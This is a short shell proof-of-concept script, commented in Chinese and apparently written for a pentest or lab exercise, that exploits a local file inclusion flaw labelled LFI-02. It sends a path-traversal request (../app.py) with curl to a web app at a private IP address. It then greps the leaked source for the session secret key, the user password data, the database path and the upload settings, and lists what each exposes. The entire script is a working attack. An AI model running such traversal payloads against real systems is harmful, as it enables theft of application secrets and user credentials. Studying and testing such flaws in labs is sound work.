# POC 2: 读取应用源码
# 漏洞编号: LFI-02
# 攻击目标: /page?name=../app.py
echo "========== POC 2: 读取 app.py 源码 =========="
echo ""
curl -s "http://192.168.40.129:5000/page?name=../app.py" | grep -oP "app\.secret_key|USERS|DB_PATH|ALLOWED_EXTENSIONS" | sort -u
echo ""
echo "【泄露的敏感信息】"
echo "- app.secret_key → Session加密密钥"
echo "- USERS → 用户密码数据"
echo "- DB_PATH → 数据库路径"
echo "- ALLOWED_EXTENSIONS → 上传安全配置"
